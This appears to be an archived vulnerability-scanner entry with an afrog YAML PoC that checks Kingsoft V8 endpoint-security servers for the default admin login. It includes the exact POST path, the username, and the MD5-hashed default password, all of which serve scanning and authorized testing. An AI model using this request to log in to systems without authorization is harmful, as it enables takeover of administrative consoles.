---
title: 'kingsoft-v8-default-password: Kingsoft V8 Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Kingsoft V8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/kingsoft-v8-default-password.yaml
biupoc_url: https://poc.biu.life/ti/AkW45KgJuFITO27lmARJ-bIhn1sa7kgkRQ7ZN2W3b94sDGxBTKhjKiBQM7GIQWgF0W1jIZSBvv8_YFY9Gl3h5MgyDg
references:
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Kingsoft_V8_Default_weak_password.json
- https://cve.imfht.com/poc_detail/0f6d27dcebd156f2df68ea794657f5907460be00?lang=en
- https://github.com/FDlucifer/firece-fish
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/_book/PeiQi_Wiki/%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20%E9%BB%98%E8%AE%A4%E5%BC%B1%E5%8F%A3%E4%BB%A4%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
- https://github.com/SleepingBag945/dddd/releases
- https://www.ddosi.org/afrog/
- https://github.com/emadshanab/goby_poc5/blob/main/Kingsoft_V8_Default_weak_password.json
---

# kingsoft-v8-default-password: Kingsoft V8 Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AkW45KgJuFITO27lmARJ-bIhn1sa7kgkRQ7ZN2W3b94sDGxBTKhjKiBQM7GIQWgF0W1jIZSBvv8_YFY9Gl3h5MgyDg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kingsoft V8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kingsoft V8 default admin login credentials were detected.

## PoC

```yaml
id: kingsoft-v8-default-password

info:
  name: Kingsoft V8 Default Password
  author: B1anda0
  severity: high
  verified: false
  description: |-
    Kingsoft V8 default admin login credentials were detected.
  reference:
    - https://www.tenable.com/plugins/nessus/105244
  tags: default-login,kingsoft,v8
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /inter/ajax.php?cmd=get_user_login_cmd
      body: '{"get_user_login_cmd":{"name":"admin","password":"21232f297a57a5a743894a0e4a801fc3"}}'
      follow_redirects: true
    expression: response.status == 200 && response.body.ibcontains(b"admin") && response.body.ibcontains(b"usersession")
expression: r0()
```

独立文件：[`pocs/2025/2025_kingsoft-v8-default-password-kingsoft-v8-default-password.yaml`](../../pocs/2025/2025_kingsoft-v8-default-password-kingsoft-v8-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/kingsoft-v8-default-password.yaml
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Kingsoft_V8_Default_weak_password.json
- https://cve.imfht.com/poc_detail/0f6d27dcebd156f2df68ea794657f5907460be00?lang=en
- https://github.com/FDlucifer/firece-fish
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/_book/PeiQi_Wiki/%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20%E9%BB%98%E8%AE%A4%E5%BC%B1%E5%8F%A3%E4%BB%A4%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
- https://github.com/SleepingBag945/dddd/releases
- https://www.ddosi.org/afrog/
- https://github.com/emadshanab/goby_poc5/blob/main/Kingsoft_V8_Default_weak_password.json
